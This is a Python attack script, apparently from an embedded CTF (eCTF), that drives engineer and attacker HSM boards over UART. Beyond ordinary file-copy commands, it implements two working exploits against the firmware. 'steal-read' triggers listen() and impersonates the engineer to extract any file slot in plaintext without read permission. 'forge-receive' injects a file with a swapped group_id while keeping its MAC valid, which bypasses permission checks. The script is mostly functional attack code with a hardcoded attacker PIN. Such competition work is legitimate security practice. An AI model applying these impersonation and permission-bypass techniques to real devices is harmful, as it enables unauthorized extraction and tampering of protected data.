"""
eCTF OC Attack Script
Coordinates engineer HSM (Listen) and attacker HSM (Receive/Read)
to copy and read files from the engineer.

Physical setup required:
  USB-UART #1 -> Engineer HSM UART0
  USB-UART #2 -> Attacker HSM UART0
  Engineer HSM UART1 <-> Attacker HSM UART1 (already wired on board)

Usage:
  # Step 1: Interrogate to find file slots
  python attack.py --eng COM_ENGINEER --atk COM_ATTACKER interrogate

  # Step 2: Receive a file from engineer slot 0 to attacker slot 0
  python attack.py --eng COM_ENGINEER --atk COM_ATTACKER receive --remote 0 --local 0

  # Step 3: Read the copied file from attacker slot 0
  python attack.py --atk COM_ATTACKER read --slot 0
"""

import argparse
import struct
import sys
import time
import threading
import queue

try:
    import serial
except ImportError:
    print("pip install pyserial")
    sys.exit(1)

# Known attacker credentials from scenario_info.yaml
ATTACKER_PIN = b'8c5601'

# Protocol constants
HEADER_MAGIC = ord('%')
ACK_PACKET = bytes([HEADER_MAGIC, ord('A'), 0x00, 0x00])

# EPCC struct layout constants (derived from firmware headers)
#   group_permission_t: uint16_t(2) + bool*3(3) + pad(1) = 6 bytes (natural alignment, no pragma pack)
#   receive_request_t (pragma pack 1): slot_t(1) + group_permission_t[8](48) = 49 bytes
#   receive_response_t (pragma pack 1): uuid[16] + file_t[8248] = 8264 bytes
#     file_t offsets (natural, within receive_response_t starting at byte 16):
#       in_use      [16:20]  uint32
#       group_id    [20:22]  uint16
#       name        [22:54]  char[32]
#       contents_len[54:56]  uint16
#       mac         [56:72]  uint8[16]
#       contents    [72:]    uint8[contents_len]
MAX_PERMS = 8
SIZEOF_GROUP_PERM = 6
SIZEOF_RECV_REQUEST = 1 + MAX_PERMS * SIZEOF_GROUP_PERM   # 49
RESP_UUID_OFF      = 0
RESP_GROUP_ID_OFF  = 20
RESP_NAME_OFF      = 22
RESP_CLEN_OFF      = 54
RESP_MAC_OFF       = 56
RESP_CONTENTS_OFF  = 72


def build_header(opcode: bytes, length: int) -> bytes:
    """Build a 4-byte protocol header."""
    assert len(opcode) == 1
    return bytes([HEADER_MAGIC]) + opcode + struct.pack('<H', length)


def recv_header(ser: serial.Serial, timeout: float = 15.0) -> bytes | None:
    """
    Read a 4-byte header from UART, syncing to the '%' magic byte.
    Returns the 4-byte header or None on timeout.
    """
    ser.timeout = timeout
    # Sync to '%'
    while True:
        b = ser.read(1)
        if not b:
            print("[-] Timeout waiting for header magic")
            return None
        if b[0] == HEADER_MAGIC:
            break
    rest = ser.read(3)
    if len(rest) < 3:
        print("[-] Timeout reading header remainder")
        return None
    return b + rest


def send_ack(ser: serial.Serial):
    """Send a bare ACK packet to firmware."""
    ser.write(ACK_PACKET)


def _recv_ack(ser: serial.Serial, timeout: float = 3.0) -> bool:
    """
    Wait for a firmware ACK, silently draining any DEBUG messages that arrive first.
    Returns True on ACK, False on timeout or unexpected opcode.
    """
    deadline = time.time() + timeout
    while time.time() < deadline:
        remaining = max(0.1, deadline - time.time())
        hdr = recv_header(ser, timeout=remaining)
        if hdr is None:
            print("[-] _recv_ack: timeout")
            return False
        opcode = bytes([hdr[1]])
        payload_len = struct.unpack_from('<H', hdr, 2)[0]
        if opcode == b'A':
            return True
        elif opcode == b'D':
            # Debug message — drain its payload and keep waiting
            if payload_len > 0:
                ser.read(payload_len)
        else:
            print(f"[-] _recv_ack: unexpected opcode {opcode!r} (len={payload_len})")
            if payload_len > 0:
                ser.read(payload_len)
            return False
    return False


def send_command(ser: serial.Serial, opcode: bytes, payload: bytes = b'') -> bool:
    """
    Send a command to the firmware with correct ACK protocol:
      1. Flush stale bytes (e.g. "Ready" debug messages) then send 4-byte header
      2. Read firmware's header ACK (skipping any debug messages)
      3. Send payload in 256-byte chunks with inter-chunk ACKs
      4. Read firmware's final payload ACK (if payload non-empty)
    """
    # Flush stale debug/ready messages before sending
    ser.reset_input_buffer()

    # Step 1: send header
    ser.write(build_header(opcode, len(payload)))

    # Step 2: read firmware's header ACK
    if not _recv_ack(ser, timeout=5.0):
        print(f"[-] send_command({opcode!r}): no header ACK")
        return False

    if not payload:
        return True

    # Step 3+4: send payload, read inter-chunk ACKs, then read final ACK
    offset = 0
    while offset < len(payload):
        chunk = payload[offset:offset + 256]
        ser.write(chunk)
        offset += len(chunk)
        if offset < len(payload):
            if not _recv_ack(ser, timeout=3.0):
                print(f"[-] send_command({opcode!r}): no inter-chunk ACK")
                return False

    # Final payload ACK from firmware
    if not _recv_ack(ser, timeout=5.0):
        print(f"[-] send_command({opcode!r}): no final payload ACK")
        return False

    return True


def read_message(ser: serial.Serial, timeout: float = 15.0) -> tuple[bytes, bytes] | None:
    """
    Read one substantive message from firmware with correct ACK protocol:
      1. Read header (skipping ACK and DEBUG messages)
      2. Send header ACK to firmware
      3. Read payload in 256-byte chunks, sending inter-chunk ACKs
      4. Send final payload ACK to firmware

    Returns (opcode, payload) or None on error.
    """
    while True:
        hdr = recv_header(ser, timeout=timeout)
        if hdr is None:
            return None

        opcode = bytes([hdr[1]])
        payload_len = struct.unpack_from('<H', hdr, 2)[0]

        # ACK messages: no ACK needed back, no payload, skip
        if opcode == b'A':
            continue

        # DEBUG messages: no ACK needed, drain payload, skip
        if opcode == b'D':
            if payload_len > 0:
                ser.read(payload_len)
            continue

        # Real message: send header ACK to firmware
        send_ack(ser)

        # Read payload
        payload = b''
        remaining = payload_len
        while remaining > 0:
            chunk_size = min(256, remaining)
            chunk = ser.read(chunk_size)
            if len(chunk) < chunk_size:
                print(f"[-] Timeout reading payload (got {len(chunk)}/{chunk_size})")
                return None
            payload += chunk
            remaining -= len(chunk)
            if remaining > 0:
                # intermediate ACK after every 256 received bytes
                send_ack(ser)

        # Final payload ACK
        if payload_len > 0:
            send_ack(ser)

        return opcode, payload


def cmd_listen(eng_ser: serial.Serial, result_queue: queue.Queue):
    """Send Listen command to engineer HSM. Run in separate thread."""
    print("[ENG] Sending Listen command...")
    if not send_command(eng_ser, b'N'):
        result_queue.put(('listen', False, None))
        return

    resp = read_message(eng_ser, timeout=20.0)
    if resp is None:
        result_queue.put(('listen', False, None))
        return
    opcode, payload = resp
    if opcode == b'N':
        print("[ENG] Listen success!")
        result_queue.put(('listen', True, payload))
    elif opcode == b'E':
        print(f"[ENG] Listen returned Error: {payload!r}")
        result_queue.put(('listen', False, payload))
    else:
        print(f"[ENG] Listen unexpected response: {opcode}")
        result_queue.put(('listen', False, payload))


def cmd_interrogate(atk_ser: serial.Serial) -> list | None:
    """
    Send Interrogate command to attacker HSM.
    Returns list of (slot, group_id, name) tuples.
    """
    print("[ATK] Sending Interrogate command...")
    if not send_command(atk_ser, b'I', ATTACKER_PIN):
        print("[ATK] Failed to send Interrogate")
        return None

    resp = read_message(atk_ser, timeout=20.0)
    if resp is None:
        print("[ATK] No response to Interrogate")
        return None
    opcode, data = resp
    if opcode == b'E':
        print(f"[ATK] Interrogate returned Error: {data!r}")
        return None
    if opcode != b'I':
        print(f"[ATK] Unexpected opcode: {opcode}")
        return None

    print(f"[ATK] Interrogate response: {len(data)} bytes")

    if len(data) < 4:
        print("[ATK] Response too short")
        return None

    num_files = struct.unpack_from('<I', data, 0)[0]
    print(f"[ATK] Engineer has {num_files} copyable file(s)")

    files = []
    offset = 4
    ENTRY_SIZE = 1 + 2 + 32  # slot + group_id + name
    for i in range(num_files):
        if offset + ENTRY_SIZE > len(data):
            print(f"[-] Truncated listing at file {i}")
            break
        slot = data[offset]
        group_id = struct.unpack_from('<H', data, offset + 1)[0]
        name_bytes = data[offset + 3:offset + 3 + 32]
        name_str = name_bytes.rstrip(b'\x00').decode('utf-8', errors='replace')
        offset += ENTRY_SIZE
        files.append((slot, group_id, name_str))
        print(f"  File {i}: slot={slot}, group=0x{group_id:04x}, name={name_str!r}")

    return files


def cmd_receive(atk_ser: serial.Serial, remote_slot: int, local_slot: int) -> bool:
    """
    Send Receive command to attacker HSM.
    Attacker connects to engineer (must be in Listen mode) and copies the file.
    """
    print(f"[ATK] Sending Receive: remote_slot={remote_slot}, local_slot={local_slot}")
    payload = ATTACKER_PIN + bytes([remote_slot, local_slot])
    if not send_command(atk_ser, b'C', payload):
        print("[ATK] Failed to send Receive")
        return False

    resp = read_message(atk_ser, timeout=20.0)
    if resp is None:
        print("[ATK] No response to Receive")
        return False
    opcode, data = resp
    if opcode == b'C':
        print(f"[ATK] Receive SUCCESS - file copied to local slot {local_slot}")
        return True
    elif opcode == b'E':
        print(f"[ATK] Receive returned Error: {data!r}")
        return False
    else:
        print(f"[ATK] Receive unexpected response: {opcode}")
        return False


def cmd_read(atk_ser: serial.Serial, slot: int) -> bytes | None:
    """
    Send Read command to attacker HSM to read a file from a local slot.
    Returns file content bytes or None on failure.
    """
    print(f"[ATK] Sending Read: slot={slot}")
    payload = ATTACKER_PIN + bytes([slot])
    if not send_command(atk_ser, b'R', payload):
        print("[ATK] Failed to send Read")
        return None

    resp = read_message(atk_ser, timeout=10.0)
    if resp is None:
        print("[ATK] No response to Read")
        return None
    opcode, data = resp
    if opcode == b'E':
        print("[ATK] Read returned Error (no Read permission for this group?)")
        return None
    if opcode != b'R':
        print(f"[ATK] Read unexpected response: {opcode}")
        return None

    if len(data) < 32:
        print("[-] Read response too short")
        return None

    filename = data[:32].rstrip(b'\x00').decode('utf-8', errors='replace')
    content = data[32:]
    print(f"[ATK] Read SUCCESS: {len(content)} bytes")
    print(f"  Filename: {filename!r}")
    print(f"  Content (hex): {content.hex()}")
    try:
        print(f"  Content (utf8): {content.decode('utf-8', errors='replace')}")
    except Exception:
        pass
    return content


def cmd_list(atk_ser: serial.Serial) -> None:
    """List files on attacker HSM."""
    print("[ATK] Sending List command...")
    if not send_command(atk_ser, b'L', ATTACKER_PIN):
        print("[ATK] Failed to send List")
        return

    resp = read_message(atk_ser, timeout=10.0)
    if resp is None:
        print("[ATK] No response")
        return
    opcode, data = resp
    if opcode == b'E':
        print("[ATK] List returned Error (wrong PIN?)")
        return

    if len(data) < 4:
        print("[ATK] List response too short")
        return

    num_files = struct.unpack_from('<I', data, 0)[0]
    print(f"[ATK] Attacker has {num_files} file(s)")
    offset = 4
    ENTRY_SIZE = 1 + 2 + 32
    for i in range(num_files):
        if offset + ENTRY_SIZE > len(data):
            break
        slot = data[offset]
        group_id = struct.unpack_from('<H', data, offset + 1)[0]
        name_bytes = data[offset + 3:offset + 3 + 32]
        name_str = name_bytes.rstrip(b'\x00').decode('utf-8', errors='replace')
        offset += ENTRY_SIZE
        print(f"  Slot {slot}: group=0x{group_id:04x}, name={name_str!r}")


def do_interrogate(eng_port: str, atk_port: str, baud: int):
    """Coordinate Listen + Interrogate."""
    print(f"[*] Opening engineer port {eng_port} and attacker port {atk_port}")
    eng_ser = serial.Serial(eng_port, baud, timeout=2)
    atk_ser = serial.Serial(atk_port, baud, timeout=2)
    time.sleep(0.5)

    result_q = queue.Queue()

    eng_thread = threading.Thread(target=cmd_listen, args=(eng_ser, result_q))
    eng_thread.start()
    time.sleep(0.5)  # ensure engineer is listening before attacker interrogates

    files = cmd_interrogate(atk_ser)

    eng_thread.join(timeout=20)
    eng_ser.close()
    atk_ser.close()
    return files


def do_receive(eng_port: str, atk_port: str, baud: int, remote_slot: int, local_slot: int):
    """Coordinate Listen + Receive."""
    print(f"[*] Opening engineer port {eng_port} and attacker port {atk_port}")
    eng_ser = serial.Serial(eng_port, baud, timeout=2)
    atk_ser = serial.Serial(atk_port, baud, timeout=2)
    time.sleep(0.5)

    result_q = queue.Queue()

    eng_thread = threading.Thread(target=cmd_listen, args=(eng_ser, result_q))
    eng_thread.start()
    time.sleep(0.5)

    success = cmd_receive(atk_ser, remote_slot, local_slot)

    eng_thread.join(timeout=20)
    eng_ser.close()
    atk_ser.close()
    return success


def do_read(atk_port: str, baud: int, slot: int):
    """Read a file from attacker HSM."""
    atk_ser = serial.Serial(atk_port, baud, timeout=2)
    time.sleep(0.5)
    content = cmd_read(atk_ser, slot)
    atk_ser.close()
    return content


def do_list(atk_port: str, baud: int):
    """List files on attacker HSM."""
    atk_ser = serial.Serial(atk_port, baud, timeout=2)
    time.sleep(0.5)
    cmd_list(atk_ser)
    atk_ser.close()


def cmd_steal_read(host_ser: serial.Serial, xfer_ser: serial.Serial, slot: int, output_path: str | None) -> bytes | None:
    """
    Exploit VULN-3 on the attacker HSM's own listen().

    listen() on the transfer interface serves any file slot with NO permission check.
    We trigger it via the host/control UART (opcode 'N'), then impersonate the
    engineer on the transfer UART to pull the file out in plaintext.

    Physical setup:
      host_ser — attacker HSM host/control UART (normal ectf-tools COM port)
      xfer_ser — USB-UART adapter wired to attacker HSM's transfer UART pins
    """
    # Step 1: Trigger listen() via host interface (LISTEN_MSG = 'N', no payload)
    print("[HOST] Sending LISTEN trigger to attacker HSM...")
    host_ser.reset_input_buffer()
    host_ser.write(build_header(b'N', 0))
    if not _recv_ack(host_ser, timeout=5.0):
        print("[-] No ACK for listen trigger")
        return None
    print("[HOST] listen() armed — firmware now blocking on transfer UART")

    # Step 2: Send RECEIVE_MSG ('C') on transfer interface
    # Payload = receive_request_t: slot byte followed by zeroed permissions (ignored by listen())
    recv_request = bytes([slot]) + b'\x00' * (SIZEOF_RECV_REQUEST - 1)
    print(f"[XFER] Sending RECEIVE_MSG for slot {slot} ({SIZEOF_RECV_REQUEST}-byte payload)...")
    if not send_command(xfer_ser, b'C', recv_request):
        print("[-] Failed to send RECEIVE_MSG on transfer interface")
        return None

    # Step 3: Receive file back — firmware sends receive_response_t (8264 bytes)
    print("[XFER] Waiting for file data from listen()...")
    resp = read_message(xfer_ser, timeout=30.0)
    if resp is None:
        print("[-] No response on transfer interface")
        return None
    opcode, data = resp
    if opcode != b'C':
        print(f"[-] Unexpected opcode on transfer: {opcode!r}")
        if opcode == b'E':
            print(f"    Error: {data!r}")
        return None
    print(f"[XFER] Received {len(data)} bytes")

    # Step 4: ACK listen() completion on host interface ('N' response, len=0)
    host_resp = read_message(host_ser, timeout=5.0)
    if host_resp:
        print(f"[HOST] listen() completed (opcode={host_resp[0]!r})")
    else:
        print("[HOST] Warning: no listen-complete response (non-fatal)")

    # Step 5: Parse receive_response_t
    if len(data) < RESP_CONTENTS_OFF:
        print(f"[-] Response too short ({len(data)} bytes, need >= {RESP_CONTENTS_OFF})")
        return None

    uuid        = data[RESP_UUID_OFF : RESP_UUID_OFF + 16]
    group_id    = struct.unpack_from('<H', data, RESP_GROUP_ID_OFF)[0]
    name        = data[RESP_NAME_OFF : RESP_NAME_OFF + 32].rstrip(b'\x00').decode('utf-8', errors='replace')
    contents_len = struct.unpack_from('<H', data, RESP_CLEN_OFF)[0]
    mac         = data[RESP_MAC_OFF : RESP_MAC_OFF + 16]
    contents    = data[RESP_CONTENTS_OFF : RESP_CONTENTS_OFF + contents_len]

    print(f"\n[+] File extracted from slot {slot}:")
    print(f"    UUID:     {uuid.hex()}")
    print(f"    Group:    0x{group_id:04x}")
    print(f"    Name:     {name!r}")
    print(f"    Length:   {contents_len} bytes")
    print(f"    MAC:      {mac.hex()}")

    if output_path:
        with open(output_path, 'wb') as f:
            f.write(contents)
        print(f"    Saved  -> {output_path}")
    else:
        print(f"    Content (hex): {contents.hex()}")
        try:
            print(f"    Content (utf8): {contents.decode('utf-8', errors='replace')}")
        except Exception:
            pass

    return contents


def cmd_forge_receive(
    host_ser: serial.Serial,
    xfer_ser: serial.Serial,
    pin: bytes,
    read_slot: int,
    write_slot: int,
    gid: int,
    name: str,
    contents: bytes,
    mac: bytes,
    uuid: bytes,
) -> bool:
    """
    Impersonate engineer HSM on transfer UART to inject a file with a chosen group_id.

    receive() only verifies MAC(contents) — it does NOT check group_id permissions.
    We keep the original contents+MAC intact (so MAC stays valid) but swap group_id
    to one the attacker can read (e.g. 0xbc7f = RWC).

    Flow:
      1. [host]  Send receive() command → firmware enters receive(), talks to transfer UART
      2. [xfer]  Read receive_request_t (firmware asking engineer for the file)
      3. [xfer]  Send crafted receive_response_t with target gid
      4. [host]  Read success — file is now stored with new gid, readable via ectf tools
    """
    FILE_IN_USE = 0xDEADBEEF
    MAX_CONTENTS_SIZE = 8192
    MAX_NAME_SIZE = 32

    # Build file_t (8248 bytes, natural alignment — no pragma pack in filesystem.h)
    name_b = name.encode()[:MAX_NAME_SIZE].ljust(MAX_NAME_SIZE, b'\x00')
    contents_padded = contents + b'\x00' * (MAX_CONTENTS_SIZE - len(contents))
    file_t = (
        struct.pack('<I', FILE_IN_USE) +   # in_use      [4]
        struct.pack('<H', gid) +           # group_id    [2]
        name_b +                           # name       [32]
        struct.pack('<H', len(contents)) + # contents_len[2]
        mac +                              # mac        [16]
        contents_padded                    # contents [8192]
    )
    assert len(file_t) == 8248, f"file_t size wrong: {len(file_t)}"

    # Build receive_response_t (8264 bytes, pragma pack(1) outer)
    response = uuid + file_t
    assert len(response) == 8264, f"response size wrong: {len(response)}"

    # Step 1: Send receive() command on host interface
    # receive_command_t = pin[6] + read_slot[1] + write_slot[1]
    host_payload = pin + bytes([read_slot, write_slot])
    print(f"[HOST] Sending receive() — read_slot={read_slot}, write_slot={write_slot}...")
    if not send_command(host_ser, b'C', host_payload):
        print("[-] Failed to send receive command")
        return False

    # Step 2: Read receive_request_t on transfer interface
    # Firmware sends this after pincheck, asking us (the "engineer") for the file
    print("[XFER] Waiting for receive_request_t from firmware...")
    req = read_message(xfer_ser, timeout=10.0)
    if req is None:
        print("[-] Timeout waiting for receive_request_t")
        return False
    opcode, req_data = req
    if opcode != b'C':
        print(f"[-] Unexpected opcode on transfer: {opcode!r}")
        return False
    print(f"[XFER] Firmware requested slot {req_data[0] if req_data else '?'} — responding with forged file")

    # Step 3: Send crafted receive_response_t
    print(f"[XFER] Sending forged file: gid=0x{gid:04x}, name={name!r}, {len(contents)} bytes...")
    if not send_command(xfer_ser, b'C', response):
        print("[-] Failed to send forged response")
        return False

    # Step 4: Read result on host interface
    print("[HOST] Waiting for receive() result...")
    host_resp = read_message(host_ser, timeout=15.0)
    if host_resp is None:
        print("[-] No response from firmware")
        return False
    opcode, data = host_resp
    if opcode == b'C':
        print(f"[+] Success! File stored at attacker slot {write_slot} with gid=0x{gid:04x}")
        print(f"    Read it: ectf tools COM18 read {pin.decode()} {write_slot} <output_path>")
        return True
    elif opcode == b'E':
        print(f"[-] Firmware rejected file: {data!r}")
        return False
    else:
        print(f"[-] Unexpected response opcode: {opcode!r}")
        return False


def do_forge_receive(host_port: str, xfer_port: str, baud: int,
                     pin: str, read_slot: int, write_slot: int,
                     gid_hex: str, name: str,
                     contents_path: str, mac_hex: str, uuid_hex: str):
    """Load file data and run the forge-receive attack."""
    pin_b   = pin.encode()
    gid     = int(gid_hex, 16)
    mac     = bytes.fromhex(mac_hex)
    uuid    = bytes.fromhex(uuid_hex)
    with open(contents_path, 'rb') as f:
        contents = f.read()

    print(f"[*] host={host_port}  xfer={xfer_port}")
    print(f"    gid=0x{gid:04x}  name={name!r}  contents={len(contents)}B")
    print(f"    mac={mac_hex}  uuid={uuid_hex}")

    host_ser = serial.Serial(host_port, baud, timeout=2)
    xfer_ser = serial.Serial(xfer_port, baud, timeout=2)
    time.sleep(0.5)
    result = cmd_forge_receive(host_ser, xfer_ser, pin_b,
                               read_slot, write_slot,
                               gid, name, contents, mac, uuid)
    host_ser.close()
    xfer_ser.close()
    return result


def do_steal_read(host_port: str, xfer_port: str, baud: int, slot: int, output_path: str | None):
    """Open ports and run the steal-read attack."""
    print(f"[*] host={host_port}  xfer={xfer_port}  slot={slot}")
    host_ser = serial.Serial(host_port, baud, timeout=2)
    xfer_ser = serial.Serial(xfer_port, baud, timeout=2)
    time.sleep(0.5)
    content = cmd_steal_read(host_ser, xfer_ser, slot, output_path)
    host_ser.close()
    xfer_ser.close()
    return content


def main():
    parser = argparse.ArgumentParser(description='eCTF OC Attack Tool')
    parser.add_argument('--eng', default='COM_ENGINEER', help='Engineer HSM COM port')
    parser.add_argument('--atk', default='COM_ATTACKER', help='Attacker HSM COM port')
    parser.add_argument('--baud', type=int, default=115200, help='Baud rate')
    sub = parser.add_subparsers(dest='cmd')

    sub.add_parser('interrogate', help='List engineer files (requires --eng and --atk)')
    sub.add_parser('list', help='List attacker local files')

    p_recv = sub.add_parser('receive', help='Copy file from engineer to attacker')
    p_recv.add_argument('--remote', type=int, required=True, help='Engineer slot number')
    p_recv.add_argument('--local', type=int, required=True, help='Attacker slot to copy into')

    p_read = sub.add_parser('read', help='Read file from attacker local slot')
    p_read.add_argument('--slot', type=int, required=True, help='Attacker slot number')

    p_forge = sub.add_parser(
        'forge-receive',
        help='Impersonate engineer on transfer UART to inject a file with chosen group_id'
             ' (bypasses receive() permission check via VULN-2+4)')
    p_forge.add_argument('--xfer', required=True, help='Attacker HSM transfer UART port')
    p_forge.add_argument('--pin', required=True, help='Attacker PIN (e.g. 58df2d)')
    p_forge.add_argument('--read-slot', type=int, default=1, help='Slot to request from "engineer" (any value, we ignore it)')
    p_forge.add_argument('--write-slot', type=int, required=True, help='Attacker slot to write forged file into')
    p_forge.add_argument('--gid', required=True, help='Target group_id as hex (e.g. bc7f for RWC)')
    p_forge.add_argument('--name', required=True, help='Filename to store (max 31 chars)')
    p_forge.add_argument('--contents', required=True, help='Path to file with raw contents')
    p_forge.add_argument('--mac', required=True, help='Original MAC as hex string (32 hex chars)')
    p_forge.add_argument('--uuid', required=True, help='Original UUID as hex string (32 hex chars)')

    p_steal = sub.add_parser(
        'steal-read',
        help='Exploit listen() permission bypass: pull file from attacker HSM via transfer UART'
             ' (no read permission needed). Requires USB-UART adapter on transfer pins.')
    p_steal.add_argument('--xfer', required=True,
                         help='Attacker HSM transfer UART port (USB-UART adapter on transfer pins)')
    p_steal.add_argument('--slot', type=int, required=True, help='File slot to extract')
    p_steal.add_argument('--output', default=None, help='Output file path (omit to print hex to stdout)')

    args = parser.parse_args()

    if args.cmd == 'interrogate':
        do_interrogate(args.eng, args.atk, args.baud)
    elif args.cmd == 'list':
        do_list(args.atk, args.baud)
    elif args.cmd == 'receive':
        do_receive(args.eng, args.atk, args.baud, args.remote, args.local)
    elif args.cmd == 'read':
        do_read(args.atk, args.baud, args.slot)
    elif args.cmd == 'forge-receive':
        do_forge_receive(args.atk, args.xfer, args.baud,
                         args.pin, args.read_slot, args.write_slot,
                         args.gid, args.name, args.contents, args.mac, args.uuid)
    elif args.cmd == 'steal-read':
        do_steal_read(args.atk, args.xfer, args.baud, args.slot, args.output)
    else:
        parser.print_help()


if __name__ == '__main__':
    main()
